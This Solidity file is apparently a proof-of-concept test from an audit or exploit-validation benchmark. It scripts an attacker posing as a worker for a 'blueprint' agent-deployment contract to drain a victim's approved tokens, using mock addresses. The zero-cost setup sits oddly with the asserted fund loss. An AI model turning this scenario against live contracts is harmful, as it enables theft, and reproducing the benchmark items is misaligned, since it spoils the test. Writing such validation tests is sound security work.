// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_467_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Admin configures a zero-cost payment token path
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        // Victim funds and approves protocol (normal setup)
        mockToken.mint(victim, 1000 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker registers a fake worker public key
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");

        // Victim selects attacker as private worker, zero-cost token
        bytes32 pid = keccak256("zero-cost-project");
        uint256 victimBalBefore = mockToken.balanceOf(victim);

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, "base64Proposal", attacker, "serverURL", address(mockToken)
        );

        // Attacker abandons the request
        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorkerAddr, attacker, "worker not attacker");

        // Claimed harm: victim lost funds
        uint256 victimBalAfter = mockToken.balanceOf(victim);
        assertGt(victimBalBefore, victimBalAfter, "victim did not lose funds");
    }
}
